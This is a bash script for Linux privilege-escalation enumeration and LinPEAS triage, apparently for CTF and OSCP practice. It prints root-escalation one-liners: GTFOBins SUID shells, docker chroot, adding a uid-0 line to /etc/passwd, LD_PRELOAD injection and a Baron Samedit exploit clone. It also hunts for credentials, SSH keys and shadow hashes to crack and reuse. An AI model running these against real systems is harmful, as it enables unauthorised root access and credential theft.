#!/usr/bin/env bash
#
# anomaly-enum.sh  --  high-signal Linux privesc tooling for CTF / OSCP / CPTS
#
# TWO MODES:
#   1. ENUM MODE   (run ON THE TARGET as your low-priv user)
#        bash anomaly-enum.sh
#        bash anomaly-enum.sh | tee loot.txt
#      Philosophy: don't match known-bad signatures (LinPEAS already does that).
#      Surface what is *out of place* vs a stock install of this distro, using
#      the package database as a ground-truth baseline. On a CTF/OSCP box the
#      thing that doesn't belong is almost always the intended path.
#
#   2. INTERPRET MODE  (run ON YOUR OWN BOX against a saved LinPEAS dump)
#        linpeas.sh -a | tee linpeas.txt      # on target, capture WITH colour
#        bash anomaly-enum.sh --parse linpeas.txt
#      LinPEAS finds plenty but buries it in thousands of lines. This reads the
#      dump, lifts the handful of high-signal findings (its own 95%/99% markers,
#      sudo, SUID, caps, creds, writable paths, groups, keys, kernel), RANKS
#      them cheapest-and-safest first, and prints a concrete exploitation
#      suggestion for each so you stop scrolling and start exploiting.
#
# Safe + read-only in both modes. Enum mode writes nothing to the target.
# Legal: only run against systems you are authorised to test (HTB/PG labs,
# your own VMs, or an engagement with written permission).

export LC_ALL=C
RED=$'\e[31m'; YEL=$'\e[33m'; GRN=$'\e[32m'; CYN=$'\e[36m'; BOLD=$'\e[1m'; RST=$'\e[0m'
if [ ! -t 1 ]; then RED=; YEL=; GRN=; CYN=; BOLD=; RST=; fi

hdr()  { printf '\n%s==== %s ====%s\n' "$CYN$BOLD" "$1" "$RST"; }
flag() { printf '%s[!]%s %s\n' "$RED$BOLD" "$RST" "$1"; }   # investigate this
note() { printf '%s[*]%s %s\n' "$YEL" "$RST" "$1"; }        # context
ok()   { printf '%s[+]%s %s\n'  "$GRN" "$RST" "$1"; }       # informational
# exploitation suggestion used by interpret mode
sugg() { printf '    %s>>%s %s\n' "$GRN$BOLD" "$RST" "$1"; }

usage() {
  cat <<EOF
anomaly-enum.sh -- Linux privesc enumeration + LinPEAS interpreter

  bash anomaly-enum.sh                 run anomaly enumeration on the TARGET
  bash anomaly-enum.sh | tee loot.txt  ...and save a copy
  bash anomaly-enum.sh --parse FILE    interpret a saved LinPEAS dump (on your box)
  bash anomaly-enum.sh -h | --help     this message

Capture a LinPEAS dump for --parse with:  linpeas.sh -a | tee linpeas.txt
EOF
}

# ===========================================================================
#  INTERPRET MODE  --  read + rank + explain a LinPEAS dump
# ===========================================================================
parse_linpeas() {
  local src="$1"
  if [ ! -r "$src" ]; then
    printf '%s[x]%s cannot read "%s"\n' "$RED" "$RST" "$src"; exit 1
  fi
  # Normalise to a clean working copy. The 95%/99% confidence tokens LinPEAS
  # prints are plain ASCII and survive this, so we keep that signal.
  #   1) strip real ANSI escape sequences (ESC [ ... letter)
  #   2) strip orphaned CSI codes left as literal text ([1;31m etc.)
  #   3) drop the box-drawing header glyphs (non-ASCII under LC_ALL=C)
  local clean; clean=$(mktemp)
  sed -r -e 's/\x1B\[[0-9;?]*[A-Za-z]//g' \
         -e 's/\[[0-9;]*m//g' \
         -e 's/[^[:print:][:space:]]//g' "$src" > "$clean"

  printf '%s\n' "$CYN$BOLD=============================================================="
  printf ' LinPEAS interpreter  --  %s\n' "$src"
  printf '==============================================================%s\n' "$RST"
  note "Findings ranked cheapest/safest first. Each >> is a suggested next step."
  note "Confirm every item against GTFOBins / HackTricks before firing."

  local HITS=0
  gi() { grep -iaE "$1" "$clean" 2>/dev/null; }   # grep clean dump, case-insens

  # ---- 0. LinPEAS's own high-confidence vectors (its 95%/99% red flags) -----
  hdr "0. LINPEAS HIGH-CONFIDENCE FLAGS  (its own 95% / 99% markers)"
  local hiconf
  hiconf=$(grep -aE '99%|95%' "$clean" | grep -viE 'cpu|%\)' | sort -u)
  if [ -n "$hiconf" ]; then
    printf '%s\n' "$hiconf" | sed 's/^/    /'
    sugg "These are LinPEAS's strongest guesses -- triage them first."
    HITS=$((HITS+1))
  else
    note "No 95%/99% markers (dump may have been captured without -a or colour)."
  fi
  # CVE callouts anywhere in the dump
  local cves
  cves=$(grep -oaE 'CVE-[0-9]{4}-[0-9]{3,7}' "$clean" | sort -u | tr '\n' ' ')
  [ -n "$cves" ] && { note "CVEs mentioned in dump: $cves"; sugg "searchsploit each; prefer a reliable PoC over the first hit."; }

  # ---- 1. Groups (root-equivalent) ----------------------------------------
  hdr "1. GROUP MEMBERSHIP"
  local gline; gline=$(grep -aiE '^(id|uid=)' "$clean" | head -1)
  [ -n "$gline" ] && printf '    %s\n' "$gline"
  local g
  for g in docker lxd lxc disk adm shadow sudo wheel; do
    if printf '%s' "$gline" | grep -qiw "$g"; then
      case "$g" in
        docker) flag "in 'docker' group"; sugg "docker run -v /:/mnt --rm -it alpine chroot /mnt sh";;
        lxd|lxc) flag "in '$g' group"; sugg "import an alpine image, init a privileged container, mount / into it (lxd-privesc)";;
        disk)   flag "in 'disk' group"; sugg "debugfs /dev/sda1  -> read/write any file incl /etc/shadow";;
        adm)    flag "in 'adm' group"; sugg "read /var/log/* for creds, auth events, and app secrets";;
        shadow) flag "in 'shadow' group"; sugg "cat /etc/shadow -> crack with hashcat -m 1800";;
        sudo|wheel) flag "in '$g' group"; sugg "you likely have sudo rights -- see section 2";;
      esac
      HITS=$((HITS+1))
    fi
  done

  # ---- 2. Sudo (rights + version) -----------------------------------------
  hdr "2. SUDO"
  # sudo version -> known universal-root CVEs
  local sver
  sver=$(grep -aiE 'sudo version' "$clean" | grep -oE '[0-9]+\.[0-9]+\.[0-9]+[a-z0-9]*' | head -1)
  if [ -n "$sver" ]; then
    note "sudo version $sver"
    # Baron Samedit affects < 1.9.5p2
    if printf '%s\n1.9.5p2\n' "$sver" | sort -V | head -1 | grep -qx "$sver" && [ "$sver" != "1.9.5p2" ]; then
      flag "sudo $sver < 1.9.5p2 -- Baron Samedit (CVE-2021-3156), needs NO sudo rights"
      sugg "git clone github.com/worawit/CVE-2021-3156; make; ./sudo-hax-me-a-sandwich"
      HITS=$((HITS+1))
    fi
  fi
  local sudol
  sudol=$(awk '/Checking.*sudo|sudo -l|Matching Defaults|may run the following/{f=1} f{print} /^$/{if(f)c++} c>3{f=0}' "$clean" | head -40)
  if grep -aiqE 'NOPASSWD|\(ALL|\(root' "$clean"; then
    grep -aiE 'NOPASSWD|\(ALL.*ALL\) ALL|\(root\)|env_keep' "$clean" | sort -u | sed 's/^/    /'
    grep -aiq '(ALL.*: *ALL.*) *ALL' "$clean" && { flag "full sudo (ALL:ALL) ALL"; sugg "sudo su -   # straight to root"; }
    grep -aiq 'NOPASSWD' "$clean" && { flag "NOPASSWD entries"; sugg "match each allowed binary on GTFOBins (e.g. sudo vim -c ':!/bin/sh')"; }
    grep -aiqE 'env_keep.*LD_(PRELOAD|LIBRARY)' "$clean" && { flag "LD_PRELOAD/LD_LIBRARY kept via env_keep"; sugg "compile x.so with _init() setuid(0); sudo LD_PRELOAD=/tmp/x.so <allowed_cmd>"; }
    HITS=$((HITS+1))
  else
    note "No obvious sudo rights parsed (may need a password to list)."
  fi

  # ---- 3. SUID binaries (map to GTFOBins) ---------------------------------
  hdr "3. SUID BINARIES  (exploitable ones mapped to GTFOBins)"
  # Pull plausible SUID paths out of the dump.
  local suids
  suids=$(grep -aoE '/[A-Za-z0-9_./-]+' "$clean" | grep -E '/(bin|sbin|usr)/' \
          | grep -vE '\.(so|so\.[0-9]|conf|log|txt|md|list)$' | sort -u)
  local found_suid=0 b base
  for b in $suids; do
    base=$(basename "$b")
    case "$base" in
      find)              echo "    $b"; sugg "$b . -exec /bin/sh -p \\; -quit"; found_suid=1;;
      bash|dash|sh)      echo "    $b"; sugg "$b -p"; found_suid=1;;
      nmap)              echo "    $b"; sugg "echo 'os.execute(\"/bin/sh\")' >x; $b --script=x   (old: --interactive)"; found_suid=1;;
      vim|vim.basic|rvim) echo "    $b"; sugg "$b -c ':py3 import os; os.execl(\"/bin/sh\",\"sh\",\"-pc\",\"reset;exec sh -p\")'"; found_suid=1;;
      less|more|man)     echo "    $b"; sugg "$b /etc/profile  then type: !/bin/sh"; found_suid=1;;
      awk|gawk|mawk)     echo "    $b"; sugg "$b 'BEGIN{system(\"/bin/sh\")}'"; found_suid=1;;
      perl)              echo "    $b"; sugg "$b -e 'use POSIX; setuid(0); exec \"/bin/sh\";'"; found_suid=1;;
      python*|php|ruby|lua|node) echo "    $b"; sugg "SUID interpreter -> setuid(0)+exec /bin/sh (see GTFOBins $base)"; found_suid=1;;
      env)               echo "    $b"; sugg "$b /bin/sh -p"; found_suid=1;;
      cp)                echo "    $b"; sugg "overwrite /etc/passwd with a 0:0 line you control"; found_suid=1;;
      dd)                echo "    $b"; sugg "dd to overwrite /etc/passwd or a root-run script"; found_suid=1;;
      tar)               echo "    $b"; sugg "tar checkpoint action (GTFOBins) or wildcard injection"; found_suid=1;;
      cat|head|base64|base32) echo "    $b"; sugg "read root-only files: $base /etc/shadow (then crack)"; found_suid=1;;
      systemctl)         echo "    $b"; sugg "write a unit with ExecStart=your payload; $b link/enable/start it"; found_suid=1;;
      nano|ed)           echo "    $b"; sugg "edit /etc/passwd or /etc/sudoers directly (GTFOBins $base)"; found_suid=1;;
    esac
  done
  if [ "$found_suid" = 0 ]; then
    note "No classic GTFOBins SUID names seen. Scan the SUID list for an UNKNOWN/custom binary;"
    note "a custom SUID that calls a bare command -> PATH hijack. (enum mode flags unowned ones.)"
  fi

  # ---- 4. Capabilities -----------------------------------------------------
  hdr "4. CAPABILITIES"
  local caps
  caps=$(grep -aiE 'cap_(setuid|setgid|dac_read_search|dac_override|sys_admin|sys_ptrace|chown)' "$clean" | sort -u)
  if [ -n "$caps" ]; then
    printf '%s\n' "$caps" | sed 's/^/    /'
    grep -qi 'cap_setuid' <<<"$caps" && sugg "cap_setuid: <bin> -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'  (python/perl)"
    grep -qi 'cap_dac_read_search' <<<"$caps" && sugg "cap_dac_read_search: read any file -> dump /etc/shadow and SSH keys"
    grep -qi 'cap_dac_override' <<<"$caps" && sugg "cap_dac_override: write any file -> add a 0:0 line to /etc/passwd"
    HITS=$((HITS+1))
  else
    note "No dangerous file capabilities seen."
  fi

  # ---- 5. Writable sensitive paths ----------------------------------------
  hdr "5. WRITABLE SENSITIVE FILES / DIRS  (write = control)"
  local w=0
  grep -aiqE '/etc/passwd.*(writ|[^r]w[^x])' "$clean" && { flag "/etc/passwd looks writable"; sugg "echo 'r00t:\$(openssl passwd pass):0:0::/root:/bin/bash' >> /etc/passwd; su r00t"; w=1; }
  grep -aiqE 'writable.*/etc/(sudoers|cron)|/etc/(sudoers|cron).*writable' "$clean" && { flag "writable sudoers/cron path"; sugg "drop a NOPASSWD rule or a root cron payload"; w=1; }
  grep -aiqE 'writable.*\.(service|timer)|/etc/systemd.*writ' "$clean" && { flag "writable systemd unit/timer"; sugg "set ExecStart= your payload; systemctl restart <unit> (or wait for timer)"; w=1; }
  grep -aiqE 'you can write.*PATH|writable.*(/usr/local/bin|/usr/bin|/bin)' "$clean" && { flag "writable dir on PATH"; sugg "PATH hijack: drop a malicious binary named after a bare command a root job calls"; w=1; }
  [ "$w" = 1 ] && HITS=$((HITS+1)) || note "No writable sensitive paths parsed (re-check the dump by hand)."

  # ---- 6. Cron -------------------------------------------------------------
  hdr "6. CRON / SCHEDULED JOBS"
  local cron
  cron=$(grep -aiE 'cron|CRONTAB|\* \* \* \*|/etc/cron' "$clean" | grep -viE 'hint|color|ARE' | sort -u | head -15)
  if [ -n "$cron" ]; then
    printf '%s\n' "$cron" | sed 's/^/    /'
    sugg "If a listed script or its dir is writable by you -> overwrite it; it runs as root."
    sugg "Nothing in cron files? run pspy on the target for time-based jobs LinPEAS can't see."
    HITS=$((HITS+1))
  else
    note "No cron entries parsed -- run pspy on the target to be sure."
  fi

  # ---- 7. Credentials (the most-buried finding) ---------------------------
  hdr "7. CREDENTIALS & SECRETS  (LinPEAS buries these -- build a ledger)"
  local creds
  creds=$(grep -aiE 'password|passwd|pwd|secret|api[_-]?key|token|DB_PASS|mysql.*-p|BEGIN .*PRIVATE KEY|\.env' "$clean" \
          | grep -aivE 'no password|password aging|passwd file|not found|PASSWD\)|password-?less|password policy|pam_' \
          | sort -u | head -40)
  if [ -n "$creds" ]; then
    printf '%s\n' "$creds" | sed 's/^/    /'
    sugg "Add every value to a credential ledger, then TRY EACH ONE on:"
    sugg "  su root / su <user>  |  ssh user@TARGET  |  the local DB  |  other web logins / vhosts"
    sugg "Reuse across contexts (app pw == SSH pw == root pw) is the #1 intended path."
    HITS=$((HITS+1))
  else
    note "No obvious secrets parsed. Grep the raw dump for the app's own config keys."
  fi
  # SSH private keys specifically
  grep -aiqE 'BEGIN (OPENSSH|RSA|EC|DSA) PRIVATE KEY|id_rsa|id_ed25519|authorized_keys' "$clean" && {
    flag "SSH key material referenced"
    sugg "readable private key -> chmod 600 key; ssh -i key user@TARGET"
    sugg "writable authorized_keys -> append your own pubkey"
    HITS=$((HITS+1))
  }

  # ---- 8. Local-only services ---------------------------------------------
  hdr "8. INTERNAL / LOCAL-ONLY SERVICES  (your remote scan never saw these)"
  local ports
  ports=$(grep -aiE '127\.0\.0\.1:[0-9]+|::1\]?:[0-9]+|LISTEN' "$clean" | sort -u | head -20)
  if [ -n "$ports" ]; then
    printf '%s\n' "$ports" | sed 's/^/    /'
    sugg "Talk to it locally (may be root / no-auth): mysql -u root -p ; redis-cli ; psql -U postgres"
    sugg "Or tunnel it out and use the web playbook: ssh -L L:127.0.0.1:P user@T  |  chisel reverse"
    HITS=$((HITS+1))
  else
    note "No local listeners parsed -- run 'ss -tlnp' on the target directly."
  fi

  # ---- 9. Kernel (last resort) --------------------------------------------
  hdr "9. KERNEL  (last resort -- can panic the box)"
  local kver
  kver=$(grep -aoE 'Linux version [0-9]+\.[0-9]+\.[0-9]+[-a-z0-9.]*' "$clean" | head -1)
  [ -z "$kver" ] && kver=$(grep -aoE '[0-9]+\.[0-9]+\.[0-9]+-[0-9]+' "$clean" | head -1)
  if [ -n "$kver" ]; then
    note "$kver"
    sugg "searchsploit linux kernel <ver>. Famous: Dirty Pipe (5.8-5.16.11), Dirty COW (<4.8.3), PwnKit (pkexec, most)."
    sugg "Only after config vectors are exhausted; a kernel crash on the exam costs you the box."
  else
    note "Kernel version not parsed."
  fi

  # ---- summary -------------------------------------------------------------
  hdr "RANKED TRIAGE ORDER"
  cat <<EOF
    1. sudo rights / groups           (sections 1-2)  cheapest + safest
    2. SUID -> GTFOBins               (section 3)
    3. Capabilities                   (section 4)
    4. Writable sensitive / cron      (sections 5-6)  write = control
    5. Credentials -> reuse EVERYWHERE (section 7)     the buried win
    6. Local-only services + tunnel   (section 8)
    7. Kernel exploit                 (section 9)      only if nothing else
EOF
  note "Parsed $HITS high-signal finding group(s). Zero does not mean secure --"
  note "fall back to enum mode (no args) and the manual cards."
  rm -f "$clean"
}

# ===========================================================================
#  argument handling
# ===========================================================================
case "$1" in
  -h|--help) usage; exit 0 ;;
  --parse)   [ -z "$2" ] && { usage; exit 1; }; parse_linpeas "$2"; exit 0 ;;
  "")        : ;;   # fall through to enum mode
  *)         printf 'unknown option: %s\n\n' "$1"; usage; exit 1 ;;
esac

# ===========================================================================
#  ENUM MODE  --  run on the target
# ===========================================================================
PKG=none
if command -v dpkg >/dev/null 2>&1; then PKG=dpkg
elif command -v rpm >/dev/null 2>&1; then PKG=rpm; fi

owner() {
  case "$PKG" in
    dpkg) dpkg -S "$1" 2>/dev/null | head -n1 ;;
    rpm)  rpm -qf "$1" 2>/dev/null | grep -v 'not owned' ;;
    *)    echo "?" ;;
  esac
}
is_unowned() {
  [ "$PKG" = none ] && return 1
  local o; o=$(owner "$1")
  [ -z "$o" ]
}

# ---------------------------------------------------------------------------
hdr "WHO AM I  (orient)"
id 2>/dev/null
note "Groups to get excited about: docker, lxd, lxc, disk, adm, sudo, wheel, shadow"
for g in docker lxd lxc disk adm shadow; do
  if id -nG 2>/dev/null | tr ' ' '\n' | grep -qx "$g"; then
    flag "You are in the '$g' group -- frequently root-equivalent on its own."
  fi
done

# ---------------------------------------------------------------------------
hdr "SUDO RIGHTS + VERSION  (check GTFOBins for each entry)"
if command -v sudo >/dev/null 2>&1; then
  SVER=$(sudo -V 2>/dev/null | grep -oiE 'version [0-9.p]+' | head -1 | awk '{print $2}')
  [ -n "$SVER" ] && {
    note "sudo version $SVER"
    if printf '%s\n1.9.5p2\n' "$SVER" | sort -V | head -1 | grep -qx "$SVER" && [ "$SVER" != "1.9.5p2" ]; then
      flag "sudo $SVER < 1.9.5p2 -- Baron Samedit (CVE-2021-3156), needs NO sudo rights."
    fi
  }
  SUDO_OUT=$(sudo -n -l 2>/dev/null)
  if [ -n "$SUDO_OUT" ]; then
    printf '%s\n' "$SUDO_OUT"
    echo "$SUDO_OUT" | grep -q 'NOPASSWD' && flag "NOPASSWD entries present -- no password needed."
    echo "$SUDO_OUT" | grep -Eq 'env_keep.*LD_PRELOAD|env_keep.*LD_LIBRARY' && \
      flag "LD_PRELOAD/LD_LIBRARY_PATH preserved via env_keep -- shared-library injection."
    echo "$SUDO_OUT" | grep -q '(ALL.*: ALL.*) ALL' && flag "Full sudo (ALL) -- straight to root."
  else
    note "sudo -l needs a password or returned nothing (try again if you have the password)."
  fi
else
  note "sudo not installed."
fi

# ---------------------------------------------------------------------------
hdr "CUSTOM / UNOWNED SUID & SGID BINARIES  (the money check)"
note "A default SUID binary belongs to a package. One that doesn't was placed here."
STD_ALLOW='^/(usr/)?s?bin/(passwd|chfn|chsh|newgrp|gpasswd|sudo|su|mount|umount|fusermount[0-9]*|ping|ping6|pkexec|at|crontab|wall|write|expiry|ssh-agent)$'
found_suid=0
while IFS= read -r f; do
  [ -z "$f" ] && continue
  found_suid=1
  if is_unowned "$f"; then
    flag "UNOWNED SUID (custom binary): $f"
  elif echo "$f" | grep -Eqv '^/(usr/)?s?bin/|^/usr/lib' ; then
    flag "SUID in non-standard location: $f"
  elif echo "$f" | grep -Eq "$STD_ALLOW"; then
    ok  "stock: $f"
  else
    note "SUID worth checking vs GTFOBins: $f"
  fi
done < <(find / -perm -4000 -type f 2>/dev/null)
[ "$found_suid" = 0 ] && note "No SUID binaries found (unusual)."

echo
note "SGID binaries (same logic, SGID is rarer as a direct vector):"
find / -perm -2000 -type f 2>/dev/null | while IFS= read -r f; do
  if is_unowned "$f"; then flag "UNOWNED SGID (custom): $f"
  else echo "    $f"; fi
done

# ---------------------------------------------------------------------------
hdr "FILE CAPABILITIES"
if command -v getcap >/dev/null 2>&1; then
  CAPS=$(getcap -r / 2>/dev/null)
  if [ -n "$CAPS" ]; then
    printf '%s\n' "$CAPS"
    echo "$CAPS" | grep -Eiq 'cap_setuid|cap_setgid'      && flag "cap_setuid/setgid -> set own UID to 0 (e.g. python/perl = instant root)."
    echo "$CAPS" | grep -Eiq 'cap_dac_read_search'        && flag "cap_dac_read_search -> read any file (/etc/shadow)."
    echo "$CAPS" | grep -Eiq 'cap_dac_override'           && flag "cap_dac_override -> write any file (/etc/passwd)."
    echo "$CAPS" | grep -Eiq 'cap_sys_admin|cap_sys_ptrace' && flag "cap_sys_admin/ptrace -> broad, usually root."
  else
    note "No file capabilities set."
  fi
else
  note "getcap not available."
fi

# ---------------------------------------------------------------------------
hdr "MODIFIED PACKAGE FILES  (tampered configs / binaries vs stock install)"
note "'5' in the flags column = file contents differ from what the package shipped."
case "$PKG" in
  dpkg)
    dpkg -V 2>/dev/null | awk '$1 ~ /5/ {print}' | while IFS= read -r line; do
      path=$(echo "$line" | awk '{print $NF}')
      if echo "$path" | grep -Eq '^/etc/(sudoers|passwd|shadow|crontab)|cron|/usr/bin|/bin|/sbin'; then
        flag "modified: $line"
      else
        note "modified: $line"
      fi
    done
    ;;
  rpm)
    rpm -Va 2>/dev/null | awk '$1 ~ /5/ {print}' | while IFS= read -r line; do
      flag "modified: $line"
    done
    ;;
  *)
    note "No dpkg/rpm -- can't baseline-verify. Fall back to LinPEAS + manual checks."
    ;;
esac

# ---------------------------------------------------------------------------
hdr "WRITABLE FILES IN SENSITIVE PLACES  (write = control)"
note "Anything you can write here is a likely root chain (cron payload, PATH hijack, passwd)."
for f in /etc/passwd /etc/shadow /etc/sudoers; do
  [ -w "$f" ] && flag "WRITABLE: $f  -> direct account/root manipulation"
done
for d in /etc/cron.d /etc/cron.daily /etc/cron.hourly /etc/cron.weekly /etc/cron.monthly \
         /etc/sudoers.d /etc/init.d /etc/systemd/system /lib/systemd/system /usr/local/bin /usr/local/sbin; do
  [ -d "$d" ] || continue
  find "$d" -writable 2>/dev/null | while IFS= read -r w; do
    flag "WRITABLE in $d: $w"
  done
done
note "Writable dirs on a privileged PATH enable PATH hijacking:"
for p in /usr/local/sbin /usr/local/bin /usr/sbin /usr/bin /sbin /bin; do
  [ -w "$p" ] && flag "WRITABLE PATH dir: $p"
done

# ---------------------------------------------------------------------------
hdr "CRON + SYSTEMD TIMERS  (static view -- also run pspy for time-based jobs)"
for c in /etc/crontab /etc/cron.d/*; do
  [ -f "$c" ] || continue
  printf '%s--- %s ---%s\n' "$BOLD" "$c" "$RST"
  cat "$c" 2>/dev/null
done
note "Scripts referenced by root cron that are writable by you = instant root:"
grep -rhoE '/[^[:space:]]+\.(sh|py|pl)' /etc/crontab /etc/cron.d/ 2>/dev/null | sort -u | while IFS= read -r s; do
  [ -e "$s" ] || continue
  if [ -w "$s" ]; then flag "WRITABLE cron script: $s"
  else note "cron script (not writable): $s"; fi
  sd=$(dirname "$s")
  [ -w "$sd" ] && flag "WRITABLE dir holding cron script: $sd"
done
if command -v systemctl >/dev/null 2>&1; then
  note "systemd timers (modern cron -- NOT in /etc/crontab):"
  systemctl list-timers --all --no-pager 2>/dev/null | head -15
  note "Writable units/timers (= root code execution via ExecStart):"
  find /etc/systemd /lib/systemd /run/systemd -name '*.service' -o -name '*.timer' 2>/dev/null \
    | while IFS= read -r u; do [ -w "$u" ] && flag "WRITABLE unit: $u"; done
fi
command -v pspy >/dev/null 2>&1 && note "pspy is present -- run it to catch hidden/time-based jobs." \
  || note "pspy not on target: upload it to catch cron jobs that aren't in crontab files."

# ---------------------------------------------------------------------------
hdr "LOCAL-ONLY SERVICES  (bound to 127.0.0.1 -- your remote scan never saw these)"
note "A root MySQL/Redis/panel on localhost is often the intended path, or tunnel it out."
if command -v ss >/dev/null 2>&1; then ss -tlnp 2>/dev/null; ss -xlp 2>/dev/null | head -10
elif command -v netstat >/dev/null 2>&1; then netstat -tlnp 2>/dev/null
else note "no ss/netstat -- try 'for p in 3306 5432 6379 27017 8080; do (echo >/dev/tcp/127.0.0.1/\$p) 2>/dev/null && echo open:\$p; done'"; fi

# ---------------------------------------------------------------------------
hdr "LOCAL CREDENTIAL HUNT  (the most-missed path -- build a ledger)"
note "Spray every hit at: su root / su user / ssh / the local DB / other logins."
for cfg in /var/www/*/wp-config.php /var/www/*/config*.php /var/www/*/.env \
           /opt/*/.env /var/www/html/config* /etc/*/*.conf; do
  [ -r "$cfg" ] 2>/dev/null && { flag "readable config: $cfg"; grep -iE 'pass|pwd|secret|db_|user' "$cfg" 2>/dev/null | head -5 | sed 's/^/        /'; }
done
note "Grepping common roots for secrets (first hits only):"
grep -rliE 'password|passwd|secret|api_?key|DB_PASS' /var/www /opt /srv /home 2>/dev/null | head -15 | sed 's/^/    /'
note "History / backups / dumps worth reading by hand:"
ls -la /home/*/.*history /root/.*history /var/backups /var/mail 2>/dev/null | sed 's/^/    /'
find / \( -name '*.sql' -o -name '*.bak' -o -name 'shadow.bak' -o -name 'passwd.bak' \) -readable 2>/dev/null | head -10 | sed 's/^/    /'

# ---------------------------------------------------------------------------
hdr "STRAY CREDENTIALS & SSH KEYS"
note "Private keys / creds left on disk are reused far more often than they should be."
find / \( -name 'id_rsa' -o -name 'id_ed25519' -o -name 'id_ecdsa' -o -name 'id_dsa' \) -readable 2>/dev/null \
  | while IFS= read -r k; do flag "readable private key: $k"; done
for ak in /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys; do
  [ -w "$ak" ] 2>/dev/null && flag "WRITABLE authorized_keys: $ak  -> append your pubkey"
done
note "Readable password hashes to crack offline (hashcat -m 1800 / john):"
for s in /etc/shadow /var/backups/shadow.bak /var/backups/passwd.bak; do
  [ -r "$s" ] 2>/dev/null && flag "READABLE: $s  -> unshadow + crack"
done

# ---------------------------------------------------------------------------
hdr "KERNEL & DISTRO  (last-resort kernel-exploit check)"
uname -a 2>/dev/null
[ -r /etc/os-release ] && grep -E 'PRETTY_NAME' /etc/os-release
note "Only reach for kernel exploits after config vectors are exhausted (instability risk)."

# ---------------------------------------------------------------------------
hdr "SUMMARY"
note "Prioritise every ${RED}[!]${RST}${YEL} line above, roughly in this order:"
cat <<'EOF'
    1. sudo rights / your group memberships      (cheapest, safest)
    2. UNOWNED or oddly-placed SUID binaries      (the custom-binary path)
    3. Dangerous capabilities
    4. Writable sensitive files / cron / timers   (write = control)
    5. Local credentials -> reuse EVERYWHERE      (su / ssh / DB / other logins)
    6. Local-only services (tunnel out if needed)
    7. Modified package files (tampered configs)
    8. Stray credentials / SSH keys / crackable hashes
    9. Kernel exploit                             (only if nothing else works)
EOF
note "This tool surfaces candidates. Confirm each against GTFOBins/HackTricks before firing."
note "Confusing LinPEAS dump? capture it then: bash anomaly-enum.sh --parse linpeas.txt"
